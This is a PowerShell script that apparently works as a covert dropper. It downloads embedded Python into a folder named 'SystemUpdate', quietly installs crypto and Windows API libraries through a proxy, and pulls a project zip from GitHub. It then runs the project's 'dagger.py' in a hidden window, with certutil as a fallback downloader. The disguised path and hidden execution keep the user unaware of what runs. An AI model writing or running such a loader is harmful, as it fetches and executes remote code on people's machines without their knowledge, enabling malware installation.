# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

# YOUR PROXY SETTINGS
$ProxyUrl = "http://127.0.0.1:17891"

$BasePath = "C:\ProgramData\SystemUpdate"
$PythonPath = "$BasePath\python_embed"
$ProjectPath = "$BasePath\my_app"
$EntryScript = "dagger.py"

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# Updated Download function to use the proxy
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { return }
    Write-Host "Downloading $Url via proxy..." -ForegroundColor Cyan
    
    # Force curl to use the proxy
    curl.exe -L -x "$ProxyUrl" -o "$Dest" "$Url" --fail --silent --show-error
    
    # Fallback to PowerShell if curl fails, also using the proxy
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        Write-Host "curl failed. Trying Invoke-WebRequest with proxy..." -ForegroundColor Yellow
        try {
            Invoke-WebRequest -Uri $Url -OutFile $Dest -Proxy $ProxyUrl -UseBasicParsing -ErrorAction Stop
        } catch {
            Write-Host "Invoke-WebRequest failed. Trying certutil (requires system proxy)..." -ForegroundColor Yellow
            certutil.exe -urlcache -f "$Url" "$Dest" | Out-Null
        }
    }
}

# 1. Download and Extract Python
$PyZip = "$BasePath\py_embed.zip"
Download-File -Url $PythonUrl -Dest $PyZip
Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
Remove-Item $PyZip -Force

$PythonExe = "$PythonPath\python.exe"

# 2. Setup PIP and Dependencies
$GetPipPath = "$BasePath\get-pip.py"
Download-File -Url $GetPipUrl -Dest $GetPipPath

# Install pip (pip also needs to know about the proxy)
Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet --proxy $ProxyUrl" -Wait -WindowStyle Hidden

# Enable 'site'
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    $Content = Get-Content $PthFile.FullName
    $NewContent = $Content -replace '#\s*import site', 'import site'
    Set-Content -Path $PthFile.FullName -Value $NewContent
}

# Install required libraries using the proxy
Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet --proxy $ProxyUrl" -Wait -WindowStyle Hidden

# 3. Download and Extract Project
$PrZip = "$BasePath\my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force

# 4. Run Application
$TargetScript = "$ProjectPath\$EntryScript"
Set-Location $ProjectPath

Write-Host "Setup complete. Starting application..." -ForegroundColor Green
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript" -WindowStyle Hidden